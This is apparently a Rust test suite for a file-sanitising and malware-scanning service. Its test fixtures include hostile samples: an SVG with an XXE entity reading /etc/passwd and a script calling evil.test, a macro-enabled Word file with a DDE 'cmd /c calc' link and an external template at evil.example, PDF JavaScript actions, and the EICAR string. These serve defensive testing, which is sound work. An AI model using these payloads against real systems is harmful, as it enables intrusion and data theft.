        let svg = br#"<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <circle cx="50" cy="50" r="40" />
  <script>fetch('https://evil.test')</script>
  <foreignObject><div>injected</div></foreignObject>
  <a xlink:href="vbscript:msgbox(1)">link</a>
</svg>"#;

        let report_svg = disarm_bytes(svg, "image/svg", "icon.svg");
        assert!(report_svg.supported);
        assert!(report_svg.modified);
        assert_eq!(report_svg.mime, "image/svg+xml");
        let clean_svg = String::from_utf8_lossy(&report_svg.sanitized_bytes);
        assert!(clean_svg.contains("<circle"));
        assert!(!clean_svg.contains("<!ENTITY"));
        assert!(!clean_svg.to_ascii_lowercase().contains("<script"));
        assert!(!clean_svg.to_ascii_lowercase().contains("foreignobject"));
        assert!(!clean_svg.to_ascii_lowercase().contains("onload="));
        assert!(!clean_svg.to_ascii_lowercase().contains("vbscript:"));
    }

    #[tokio::test]
    async fn clamav_service_speaks_zinstream_against_mock_clamd() {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        use tokio::net::TcpListener;

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap().to_string();

        let server = tokio::spawn(async move {
            for _ in 0..3 {
                let (mut sock, _) = listener.accept().await.unwrap();
                let mut cmd = Vec::new();
                let mut b = [0u8; 1];
                while sock.read_exact(&mut b).await.is_ok() {
                    if b[0] == 0 {
                        break;
                    }
                    cmd.push(b[0]);
                }
                if cmd == b"zPING" {
                    sock.write_all(b"PONG\0").await.unwrap();
                } else if cmd == b"zINSTREAM" {
                    let mut payload = Vec::new();
                    loop {
                        let mut len_buf = [0u8; 4];
                        sock.read_exact(&mut len_buf).await.unwrap();
                        let chunk_len = u32::from_be_bytes(len_buf) as usize;
                        if chunk_len == 0 {
                            break;
                        }
                        let mut chunk = vec![0u8; chunk_len];
                        sock.read_exact(&mut chunk).await.unwrap();
                        payload.extend_from_slice(&chunk);
                    }
                    if payload.windows(5).any(|w| w == b"EICAR") {
                        sock.write_all(b"stream: Win.Test.EICAR_HDB-1 FOUND\0")
                            .await
                            .unwrap();
                    } else {
                        sock.write_all(b"stream: OK\0").await.unwrap();
                    }
                }
            }
        });

        assert!(ping_clamd_tcp(&addr).await.unwrap());

        let svc = ClamAvService::with_addr(&addr);

        // 1. EICAR payload -> FOUND, CLAMAV-1 (1000), KEY_VALUE, av.virus_name tag
        let req_bad = make_request(
            "eicar.com",
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*".to_vec(),
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_bad = svc.execute(&req_bad).await.unwrap();
        assert_eq!(out_bad.total_score(), 1000);
        assert_eq!(out_bad.sections.len(), 1);
        assert_eq!(out_bad.sections[0].body_format, BodyFormat::KeyValue);
        assert_eq!(
            out_bad.sections[0].heuristic.as_ref().unwrap().heur_id,
            "CLAMAV-1"
        );
        assert_eq!(
            out_bad.sections[0].tags.get("av.virus_name").unwrap(),
            &vec!["Win.Test.EICAR_HDB-1".to_string()]
        );

        // 2. Clean payload -> OK, empty output
        let req_clean = make_request(
            "clean.txt",
            b"totally harmless text document".to_vec(),
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_clean = svc.execute(&req_clean).await.unwrap();
        assert_eq!(out_clean.total_score(), 0);
        assert!(out_clean.sections.is_empty());

        server.await.unwrap();

        // 3. A configured but unreachable daemon is an error, never an empty "clean" result
        let offline_svc = ClamAvService::with_addr("127.0.0.1:1");
        assert_eq!(
            offline_svc.scan_engine("TLP:CLEAR", &Default::default()),
            Some(ScanEngineAvailability::Ready)
        );
        assert!(offline_svc.execute(&req_clean).await.is_err());

        // 4. A remote daemon is withheld from restricted files, and that is reported
        let remote_svc = ClamAvService::with_addr("9.9.9.9:3310");
        assert!(matches!(
            remote_svc.scan_engine("TLP:RED", &Default::default()),
            Some(ScanEngineAvailability::Withheld(_))
        ));
    }

    async fn spawn_mock_http_server(
        handler: impl Fn(String, String) -> (u16, String) + Send + Sync + 'static,
    ) -> (String, Arc<std::sync::atomic::AtomicUsize>) {
        use std::sync::atomic::{AtomicUsize, Ordering};
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        use tokio::net::TcpListener;

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = format!("http://{}", listener.local_addr().unwrap());
        let counter = Arc::new(AtomicUsize::new(0));
        let counter_clone = counter.clone();
        let handler = Arc::new(handler);

        tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                counter_clone.fetch_add(1, Ordering::SeqCst);
                let h = handler.clone();
                tokio::spawn(async move {
                    let mut buf = vec![0u8; 16_384];
                    let n = sock.read(&mut buf).await.unwrap_or(0);
                    let req_str = String::from_utf8_lossy(&buf[..n]).into_owned();
                    let first_line = req_str.lines().next().unwrap_or("");
                    let mut parts = first_line.split_whitespace();
                    let method = parts.next().unwrap_or("GET").to_string();
                    let path = parts.next().unwrap_or("/").to_string();
                    let (status, body) = h(method, path);
                    let reason = match status {
                        200 => "OK",
                        404 => "Not Found",
                        _ => "Error",
                    };
                    let resp = format!(
                        "HTTP/1.1 {status} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        });

        (url, counter)
    }

    #[tokio::test]
    async fn external_intel_services_parse_mock_responses_and_enforce_tlp_red_guardrail() {
        use std::sync::atomic::Ordering;

        // 1. MetaDefender mock (>= 3 hits -> MD-1 score 750)
        let (md_url, md_hits) = spawn_mock_http_server(|_method, path| {
            if path.starts_with("/v4/hash/") {
                (
                    200,
                    serde_json::json!({
                        "data_id": "abc123",
                        "scan_results": {
                            "total_avs": 30,
                            "total_detected_avs": 4,
                            "scan_details": {
                                "ClamAV": { "scan_result_i": 1, "threat_found": "Trojan.Test", "def_time": "2026-12-17" },
                                "ESET": { "scan_result_i": 1, "threat_found": "Win32/Agent", "def_time": "2026-12-17" },
                                "Defender": { "scan_result_i": 1, "threat_found": "Trojan:Win32/Test", "def_time": "2026-12-17" },
                                "BitDefender": { "scan_result_i": 0, "threat_found": "", "def_time": "2026-12-17" }
                            }
                        }
                    })
                    .to_string(),
                )
            } else {
                (404, "{}".to_string())
            }
        })
        .await;

        let md_svc = MetaDefenderService::with_config("test-md-key", &md_url);
        let req_clear = make_request(
            "sample.bin",
            b"suspicious sample".to_vec(),
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_md = md_svc.execute(&req_clear).await.unwrap();
        assert_eq!(out_md.total_score(), 750);
        assert_eq!(out_md.sections[0].body_format, BodyFormat::Table);
        assert_eq!(
            out_md.sections[0].heuristic.as_ref().unwrap().heur_id,
            "MD-1"
        );
        assert!(out_md.sections[0].tags.contains_key("av.virus_name"));
        assert_eq!(md_hits.load(Ordering::SeqCst), 1);

        // TLP:RED guardrail must block outbound HTTP completely (request counter stays 1!)
        let mut req_red = make_request(
            "secret.bin",
            b"classified payload".to_vec(),
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        req_red.file_info.classification = "TLP:RED".to_string();
        let out_md_red = md_svc.execute(&req_red).await.unwrap();
        assert_eq!(out_md_red.total_score(), 0);
        assert!(out_md_red.sections[0].title_text.contains("TLP:RED"));
        assert_eq!(
            md_hits.load(Ordering::SeqCst),
            1,
            "TLP:RED file must NEVER trigger an outbound HTTP request"
        );

        // 2. VirusTotal mock (2 malicious -> VT-2 score 300)
        let (vt_url, vt_hits) = spawn_mock_http_server(|_method, path| {
            if path.starts_with("/api/v3/files/") {
                (
                    200,
                    serde_json::json!({
                        "data": {
                            "attributes": {
                                "last_analysis_stats": {
                                    "malicious": 2,
                                    "suspicious": 0,
                                    "undetected": 60,
                                    "harmless": 0
                                },
                                "popular_threat_classification": {
                                    "suggested_threat_label": "trojan.loader/agent"
                                },
                                "last_analysis_results": {
                                    "Microsoft": { "category": "malicious", "engine_name": "Microsoft", "result": "Trojan:Win32/Loader", "engine_update": "20261217" },
                                    "Kaspersky": { "category": "malicious", "engine_name": "Kaspersky", "result": "HEUR:Trojan.Generic", "engine_update": "20261217" },
                                    "CleanAV": { "category": "undetected", "engine_name": "CleanAV", "result": null, "engine_update": "20261217" }
                                }
                            }
                        }
                    })
                    .to_string(),
                )
            } else {
                (404, "{}".to_string())
            }
        })
        .await;

        let vt_svc = VirusTotalService::with_config("test-vt-key", &vt_url);
        let out_vt = vt_svc.execute(&req_clear).await.unwrap();
        assert_eq!(out_vt.total_score(), 300);
        assert_eq!(out_vt.sections[0].body_format, BodyFormat::Table);
        assert_eq!(
            out_vt.sections[0].heuristic.as_ref().unwrap().heur_id,
            "VT-2"
        );
        assert!(out_vt.sections[0].tags.contains_key("av.virus_name"));
        assert_eq!(vt_hits.load(Ordering::SeqCst), 1);

        let out_vt_red = vt_svc.execute(&req_red).await.unwrap();
        assert_eq!(out_vt_red.total_score(), 0);
        assert_eq!(vt_hits.load(Ordering::SeqCst), 1);

        // 3. CAPEv2 mock (search -> report with malscore 8.4, signatures+TTPs, behavior.processes, CAPE.configs)
        let (cape_url, cape_hits) = spawn_mock_http_server(|_method, path| {
            if path.starts_with("/apiv2/tasks/search/sha256/") {
                (
                    200,
                    serde_json::json!({
                        "error": false,
                        "data": [{ "id": 42, "status": "reported" }]
                    })
                    .to_string(),
                )
            } else if path == "/apiv2/tasks/get/report/42/json/" {
                (
                    200,
                    serde_json::json!({
                        "malscore": 8.4,
                        "info": { "package": "exe" },
                        "signatures": [
                            {
                                "name": "injection_createremotethread",
                                "severity": 3,
                                "description": "Injected code into remote process",
                                "ttps": ["T1055", "T1055.001"]
                            }
                        ],
                        "behavior": {
                            "processes": [
                                {
                                    "process_id": 1000,
                                    "parent_id": 400,
                                    "process_name": "dropper.exe",
                                    "command_line": "C:\\Users\\Public\\dropper.exe"
                                },
                                {
                                    "process_id": 1044,
                                    "parent_id": 1000,
                                    "process_name": "powershell.exe",
                                    "command_line": "powershell.exe -enc AAAA"
                                }
                            ]
                        },
                        "CAPE": {
                            "configs": [
                                { "CobaltStrike": { "C2": ["https://c2.evil/beacon"] } }
                            ]
                        }
                    })
                    .to_string(),
                )
            } else {
                (404, "{}".to_string())
            }
        })
        .await;

        let cape_svc = CapeSandboxService::with_config(&cape_url, Some("secret-tok".into()), false);
        let out_cape = cape_svc.execute(&req_clear).await.unwrap();
        assert_eq!(out_cape.total_score(), 800);
        assert_eq!(
            out_cape.sections[0].heuristic.as_ref().unwrap().heur_id,
            "CAPE-1"
        );
        assert!(out_cape.sections[0]
            .heuristic
            .as_ref()
            .unwrap()
            .attack_ids
            .contains(&"T1055".to_string()));
        assert!(out_cape
            .sections
            .iter()
            .any(|s| s.body_format == BodyFormat::ProcessTree));
        assert!(out_cape
            .sections
            .iter()
            .any(|s| s.tags.contains_key("attribution.family")));
        assert_eq!(cape_hits.load(Ordering::SeqCst), 2);

        // A CAPE server on the own network may have TLP:RED files, and one outside may not.
        let out_cape_red = cape_svc.execute(&req_red).await.unwrap();
        assert_eq!(out_cape_red.total_score(), 800);
        let outside = CapeSandboxService::with_config("https://9.9.9.9", None, true);
        let out_cape_red = outside.execute(&req_red).await.unwrap();
        assert!(out_cape_red.sections[0].title_text.contains("Blocked"));

        // 4. Unconfigured external services gracefully return empty output with zero errors
        let empty_md = MetaDefenderService::new()
            .execute(&req_clear)
            .await
            .unwrap();
        let empty_vt = VirusTotalService::new().execute(&req_clear).await.unwrap();
        let empty_cape = CapeSandboxService::new().execute(&req_clear).await.unwrap();
        assert!(empty_md.sections.is_empty());
        assert!(empty_vt.sections.is_empty());
        assert!(empty_cape.sections.is_empty());
    }

    fn crc32_ieee(data: &[u8]) -> u32 {
        let mut crc = 0xFFFF_FFFFu32;
        for &b in data {
            crc ^= b as u32;
            for _ in 0..8 {
                if (crc & 1) != 0 {
                    crc = (crc >> 1) ^ 0xEDB8_8320;
                } else {
                    crc >>= 1;
                }
            }
        }
        !crc
    }

    fn make_dirty_jpeg(with_exif: bool, with_comment: bool, trailing: &[u8]) -> Vec<u8> {
        let mut img = image::RgbImage::new(4, 4);
        for y in 0..4 {
            for x in 0..4 {
                img.put_pixel(x, y, image::Rgb([(x * 40) as u8, (y * 50) as u8, 128]));
            }
        }
        let mut base_cur = Cursor::new(Vec::new());
        img.write_to(&mut base_cur, image::ImageFormat::Jpeg)
            .unwrap();
        let base = base_cur.into_inner();
        assert!(base.starts_with(&[0xFF, 0xD8]));

        let mut jpg = Vec::with_capacity(base.len() + 128 + trailing.len());
        // SOI
        jpg.extend_from_slice(&[0xFF, 0xD8]);
        // Optional APP1 (EXIF) — metadata
        if with_exif {
            let exif_payload = b"Exif\x00\x00SecretAuthorGPS=37.7749,-122.4194";
            jpg.extend_from_slice(&[0xFF, 0xE1]);
            jpg.extend_from_slice(&((exif_payload.len() + 2) as u16).to_be_bytes());
            jpg.extend_from_slice(exif_payload);
        }
        // Optional COM comment — metadata
        if with_comment {
            let com_payload = b"Created by MalwareToolkit v9";
            jpg.extend_from_slice(&[0xFF, 0xFE]);
            jpg.extend_from_slice(&((com_payload.len() + 2) as u16).to_be_bytes());
            jpg.extend_from_slice(com_payload);
        }
        // Append real valid JPEG body (JFIF APP0, DQT, SOF0, DHT, SOS, EOI)
        jpg.extend_from_slice(&base[2..]);
        // Optional trailing polyglot payload
        jpg.extend_from_slice(trailing);
        jpg
    }

    fn push_png_chunk(buf: &mut Vec<u8>, chunk_type: &[u8; 4], data: &[u8]) {
        buf.extend_from_slice(&(data.len() as u32).to_be_bytes());
        buf.extend_from_slice(chunk_type);
        buf.extend_from_slice(data);
        let mut crc_input = Vec::with_capacity(4 + data.len());
        crc_input.extend_from_slice(chunk_type);
        crc_input.extend_from_slice(data);
        buf.extend_from_slice(&crc32_ieee(&crc_input).to_be_bytes());
    }

    fn make_dirty_png(with_text: bool, with_exif: bool, trailing: &[u8]) -> Vec<u8> {
        let mut img = image::RgbImage::new(4, 4);
        for y in 0..4 {
            for x in 0..4 {
                img.put_pixel(x, y, image::Rgb([(x * 40) as u8, (y * 50) as u8, 200]));
            }
        }
        let mut base_cur = Cursor::new(Vec::new());
        img.write_to(&mut base_cur, image::ImageFormat::Png)
            .unwrap();
        let base = base_cur.into_inner();
        let iend_pos = base.windows(4).position(|w| w == b"IEND").unwrap() - 4;

        let mut png = Vec::with_capacity(base.len() + 128 + trailing.len());
        png.extend_from_slice(&base[..iend_pos]);
        if with_text {
            push_png_chunk(&mut png, b"tEXt", b"Author\x00InternalSecretUser");
        }
        if with_exif {
            push_png_chunk(&mut png, b"eXIf", b"MM\x00\x2aSecretCameraSerial");
        }
        png.extend_from_slice(&base[iend_pos..]);
        // Optional trailing polyglot bytes
        png.extend_from_slice(trailing);
        png
    }

    fn make_malicious_docm_with_metadata() -> Vec<u8> {
        let content_types = r#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
  <Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
  <Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>
</Types>"#;

        let root_rels = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>
</Relationships>"#;

        let doc_rels = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>
</Relationships>"#;

        let doc_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Board Memo</w:t></w:r></w:p>
    <ddeLink ddeService="cmd" ddeTopic="/c calc"/>
  </w:body>
</w:document>"#;

        let core_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:creator>Alice SecretAuthor</dc:creator>
</cp:coreProperties>"#;

        let app_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties">
  <Company>SecretCorp</Company>
</Properties>"#;

        make_zip(&[
            ("[Content_Types].xml", content_types.as_bytes()),
            ("_rels/.rels", root_rels.as_bytes()),
            ("word/document.xml", doc_xml.as_bytes()),
            ("word/_rels/document.xml.rels", doc_rels.as_bytes()),
            ("word/vbaProject.bin", b"FAKE_VBA_BYTES"),
            ("docProps/core.xml", core_xml.as_bytes()),
            ("docProps/app.xml", app_xml.as_bytes()),
        ])
    }

    #[test]
    fn the_page_shown_first_is_a_link_and_not_an_action() {
        use gantry_models::{CdrOutcome, CdrPolicy, PolicyAction};
        let pdf = |action: &str| {
            format!(
                "%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction {action} >>\nendobj\n\
                 2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n\
                 3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 9 9] >>\nendobj\n\
                 4 0 obj\n<< /S /GoTo /D [3 0 R /Fit] >>\nendobj\n\
                 trailer\n<< /Root 1 0 R /Size 5 >>\n%%EOF"
            )
        };
        let mut no_actions = CdrPolicy::preset_default();
        no_actions.pdf.actions = PolicyAction::Disallow;
        let mut keep_links = no_actions.clone();
        keep_links.pdf.internal_hyperlinks = PolicyAction::Allow;
        for (action, policy, outcome, kept) in [
            ("[3 0 R /Fit]", &no_actions, CdrOutcome::Sanitised, false),
            ("4 0 R", &no_actions, CdrOutcome::Sanitised, false),
            ("[3 0 R /Fit]", &keep_links, CdrOutcome::Sanitised, true),
            (
                "<< /S /JavaScript /JS (a) >>",
                &no_actions,
                CdrOutcome::Disallowed,
                false,
            ),
            (
                "<< /S /URI /URI (https://a.example/) >>",
                &keep_links,
                CdrOutcome::Disallowed,
                false,
            ),
        ] {
            let (report, bytes) =
                protect_bytes(pdf(action).as_bytes(), "document/pdf", "a.pdf", policy);
            assert_eq!(
                report.outcome, outcome,
                "{action}: {:?}",
                report.issue_items
            );
            let text = String::from_utf8_lossy(&bytes.unwrap_or_default()).into_owned();
            assert_eq!(text.contains("/OpenAction"), kept, "{action}: {text}");
        }
    }

    #[test]
    fn cdr_policy_allow_sanitise_disallow_on_ooxml_and_pdf() {
        use gantry_models::{CdrOutcome, CdrPolicy, PolicyAction};

        let docm = make_malicious_docm_with_metadata();

        // 1. Default policy (Sanitise): strips VBA, DDE, external rel, AND docProps/core.xml + app.xml
        let (rep_def, bytes_def) = protect_bytes(
            &docm,
            "document/office/word",
            "memo.docm",
            &CdrPolicy::preset_default(),
        );
        assert_eq!(rep_def.outcome, CdrOutcome::Sanitised);
        assert_eq!(rep_def.sanitized_filename, "memo.docx");
        let clean_docm = bytes_def.expect("sanitised bytes must be returned");
        assert!(rep_def
            .sanitisation_items
            .iter()
            .any(|i| i.code == "OOXML-VBA"));
        assert!(rep_def
            .sanitisation_items
            .iter()
            .any(|i| i.code == "OOXML-META"));
        let mut z_def = zip::ZipArchive::new(Cursor::new(&clean_docm)).unwrap();
        let names_def: Vec<String> = (0..z_def.len())
            .map(|i| z_def.by_index(i).unwrap().name().unwrap().to_string())
            .collect();
        assert!(!names_def.iter().any(|n| n.contains("vbaProject")));
        // core.xml and app.xml are preserved structurally with private metadata scrubbed via quick-xml
        {
            use std::io::Read as _;
            let mut core_out = String::new();
            z_def
                .by_name("docProps/core.xml")
                .unwrap()
                .read_to_string(&mut core_out)
                .unwrap();
            assert!(!core_out.contains("Alice SecretAuthor"));
            let mut app_out = String::new();
            z_def
                .by_name("docProps/app.xml")
                .unwrap()
                .read_to_string(&mut app_out)
                .unwrap();
            assert!(!app_out.contains("SecretCorp"));
        }

        // 2. Strict policy (Disallow macros & DDE): returns Disallowed and None bytes
        let (rep_strict, bytes_strict) = protect_bytes(
            &docm,
            "document/office/word",
            "memo.docm",
            &CdrPolicy::preset_strict(),
        );
        assert_eq!(rep_strict.outcome, CdrOutcome::Disallowed);
        assert!(bytes_strict.is_none());
        assert_eq!(rep_strict.sanitized_size, 0);
        assert!(rep_strict
            .issue_items
            .iter()
            .any(|i| i.code == "OOXML-VBA" && i.action_taken == "disallowed"));

        // 3. Permissive policy (Allow metadata & external_links, Sanitise macros & DDE)
        let (rep_perm, bytes_perm) = protect_bytes(
            &docm,
            "document/office/word",
            "memo.docm",
            &CdrPolicy::preset_permissive(),
        );
        assert_eq!(rep_perm.outcome, CdrOutcome::Sanitised);
        let perm_bytes = bytes_perm.unwrap();
        let mut z_perm = zip::ZipArchive::new(Cursor::new(&perm_bytes)).unwrap();
        let names_perm: Vec<String> = (0..z_perm.len())
            .map(|i| z_perm.by_index(i).unwrap().name().unwrap().to_string())
            .collect();
        // Macros stripped, metadata preserved!
        assert!(!names_perm.iter().any(|n| n.contains("vbaProject")));
        assert!(names_perm.contains(&"docProps/core.xml".to_string()));
        assert!(names_perm.contains(&"docProps/app.xml".to_string()));
        assert!(rep_perm
            .content_items
            .iter()
            .any(|i| i.code == "OOXML-META" && i.action_taken == "allowed"));

        // 4. All-Allow custom OOXML policy leaves docm untouched -> Clean
        let mut allow_all = CdrPolicy::preset_default();
        allow_all.name = "allow-all".to_string();
        allow_all.ooxml.macros = PolicyAction::Allow;
        allow_all.ooxml.activex = PolicyAction::Allow;
        allow_all.ooxml.embedded_files = PolicyAction::Allow;
        allow_all.ooxml.external_links = PolicyAction::Allow;
        allow_all.ooxml.dde_connections = PolicyAction::Allow;
        allow_all.ooxml.metadata = PolicyAction::Allow;
        let (rep_allow, bytes_allow) =
            protect_bytes(&docm, "document/office/word", "memo.docm", &allow_all);
        assert_eq!(rep_allow.outcome, CdrOutcome::Clean);
        assert_eq!(rep_allow.sanitized_filename, "memo.docm");
        assert_eq!(bytes_allow.unwrap(), docm);

        // 5. PDF Allow vs Sanitise vs Disallow (including /AcroForm, /URI, /Metadata, /Info, /JavaScript)
        let pdf = b"%PDF-1.7\n\
1 0 obj\n\
<< /Type /Catalog /Pages 2 0 R /AcroForm 5 0 R /Metadata 6 0 R /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\n\
endobj\n\
2 0 obj\n\
<< /Type /Pages /Count 0 /Kids [] /A << /S /URI /URI (https://example.org/doc) >> >>\n\
endobj\n\
trailer\n\
<< /Root 1 0 R /Info 7 0 R >>\n\
%%EOF";

        // Default sanitises all risky PDF keys including AcroForm, Metadata, Info, URI, JS
        let (pdf_def, pdf_def_bytes) = protect_bytes(
            pdf,
            "document/pdf",
            "form.pdf",
            &CdrPolicy::preset_default(),
        );
        assert_eq!(pdf_def.outcome, CdrOutcome::Sanitised);
        let pdf_def_str = String::from_utf8_lossy(&pdf_def_bytes.unwrap()).into_owned();
        assert!(!pdf_def_str.contains("/JavaScript"));
        assert!(!pdf_def_str.contains("/AcroForm"));
        assert!(!pdf_def_str.contains("/Metadata"));
        assert!(!pdf_def_str.contains("/Info"));
        assert!(!pdf_def_str.contains("/URI"));
        assert!(pdf_def
            .sanitisation_items
            .iter()
            .any(|i| i.code == "PDF-ACROFORM"));
        assert!(pdf_def
            .sanitisation_items
            .iter()
            .any(|i| i.code == "PDF-META"));

        // Strict disallows PDF JavaScript -> None bytes
        let (pdf_strict, pdf_strict_bytes) =
            protect_bytes(pdf, "document/pdf", "form.pdf", &CdrPolicy::preset_strict());
        assert_eq!(pdf_strict.outcome, CdrOutcome::Disallowed);
        assert!(pdf_strict_bytes.is_none());
        assert!(pdf_strict
            .issue_items
            .iter()
            .any(|i| i.code == "PDF-JS" && i.action_taken == "disallowed"));

        // Permissive allows PDF metadata (/Info, /Metadata) and external_links (/URI) while stripping JS
        let (pdf_perm, pdf_perm_bytes) = protect_bytes(
            pdf,
            "document/pdf",
            "form.pdf",
            &CdrPolicy::preset_permissive(),
        );
        assert_eq!(pdf_perm.outcome, CdrOutcome::Sanitised);
        let pdf_perm_str = String::from_utf8_lossy(&pdf_perm_bytes.unwrap()).into_owned();
        assert!(!pdf_perm_str.contains("/JavaScript"));
        assert!(pdf_perm_str.contains("/URI"));
        assert!(pdf_perm_str.contains("/Metadata"));
        assert!(pdf_perm_str.contains("/Info"));
    }

    #[tokio::test]
    async fn cdr_image_engine_strips_jpeg_and_png_metadata_and_trailing_polyglots() {
        use gantry_models::{CdrOutcome, CdrPolicy};

        // 1. Dirty JPEG with APP1 EXIF + COM comment + trailing polyglot ZIP payload after FF D9
        let dirty_jpg = make_dirty_jpeg(true, true, b"PK\x03\x04POLYGLOT_PAYLOAD");
        let (jpg_rep, jpg_clean_opt) = protect_bytes(
            &dirty_jpg,
            "image/jpeg",
            "photo.jpg",
            &CdrPolicy::preset_default(),
        );
        assert_eq!(jpg_rep.engine, "image-cdr");
        assert_eq!(jpg_rep.outcome, CdrOutcome::Sanitised);
        assert_eq!(jpg_rep.mime, "image/jpeg");
        assert!(jpg_rep
            .sanitisation_items
            .iter()
            .any(|i| i.code == "IMG-EXIF"));
        assert!(jpg_rep
            .sanitisation_items
            .iter()
            .any(|i| i.code == "IMG-COM"));
        assert!(jpg_rep
            .sanitisation_items
            .iter()
            .any(|i| i.code == "IMG-TRAILING"));
        let jpg_clean = jpg_clean_opt.expect("sanitised JPEG bytes");
        assert!(jpg_clean.starts_with(&[0xFF, 0xD8, 0xFF, 0xE0]));
        assert!(jpg_clean.ends_with(&[0xFF, 0xD9]));
        assert!(!jpg_clean.windows(4).any(|w| w == b"Exif"));
        assert!(!jpg_clean.windows(7).any(|w| w == b"Malware"));
        assert!(!jpg_clean.windows(8).any(|w| w == b"POLYGLOT"));
        // Cleanly re-encoded JPEG is valid and decodable
        assert!(image::load_from_memory(&jpg_clean).is_ok());
        // Re-running CDR on cleaned JPEG yields Clean (idempotent!)
        let (jpg_recheck, _) = protect_bytes(
            &jpg_clean,
            "image/jpeg",
            "photo.jpg",
            &CdrPolicy::preset_default(),
        );
        assert_eq!(jpg_recheck.outcome, CdrOutcome::Clean);

        // Strict policy disallows trailing polyglot data on JPEG
        let (jpg_strict, jpg_strict_bytes) = protect_bytes(
            &dirty_jpg,
            "image/jpeg",
            "photo.jpg",
            &CdrPolicy::preset_strict(),
        );
        assert_eq!(jpg_strict.outcome, CdrOutcome::Disallowed);
        assert!(jpg_strict_bytes.is_none());
        assert!(jpg_strict
            .issue_items
            .iter()
            .any(|i| i.code == "IMG-TRAILING"));

        // 2. Dirty PNG with tEXt + eXIf + trailing polyglot after IEND
        let dirty_png = make_dirty_png(true, true, b"TRAILING_SHELLCODE_PAYLOAD");
        let (png_rep, png_clean_opt) = protect_bytes(
            &dirty_png,
            "image/png",
            "diagram.png",
            &CdrPolicy::preset_default(),
        );
        assert_eq!(png_rep.engine, "image-cdr");
        assert_eq!(png_rep.outcome, CdrOutcome::Sanitised);
        assert_eq!(png_rep.mime, "image/png");
        assert!(png_rep
            .sanitisation_items
            .iter()
            .any(|i| i.code == "IMG-METADATA"));
        assert!(png_rep
            .sanitisation_items
            .iter()
            .any(|i| i.code == "IMG-EXIF"));
        assert!(png_rep
            .sanitisation_items
            .iter()
            .any(|i| i.code == "IMG-TRAILING"));
        let png_clean = png_clean_opt.expect("sanitised PNG bytes");
        assert!(png_clean.starts_with(b"\x89PNG\r\n\x1a\n"));
        // Cleanly re-encoded PNG is valid decodable image with IHDR, IDAT, IEND
        assert!(image::load_from_memory(&png_clean).is_ok());
        assert!(png_clean.windows(4).any(|w| w == b"IHDR"));
        assert!(png_clean.windows(4).any(|w| w == b"IDAT"));
        assert!(png_clean.windows(4).any(|w| w == b"IEND"));
        // Stripped tEXt, eXIf, trailing payload
        assert!(!png_clean.windows(4).any(|w| w == b"tEXt"));
        assert!(!png_clean.windows(4).any(|w| w == b"eXIf"));
        assert!(!png_clean.windows(9).any(|w| w == b"SHELLCODE"));
        // Ends cleanly right after IEND chunk (12 bytes total for IEND)
        let iend_pos = png_clean.windows(4).position(|w| w == b"IEND").unwrap();
        assert_eq!(iend_pos + 8, png_clean.len());

        // Re-running on clean PNG yields Clean
        let (png_recheck, _) = protect_bytes(
            &png_clean,
            "image/png",
            "diagram.png",
            &CdrPolicy::preset_default(),
        );
        assert_eq!(png_recheck.outcome, CdrOutcome::Clean);

        // Verify CdrSanitizerService accepts JPEG and produces supplementary artifact
        let svc = CdrSanitizerService::new();
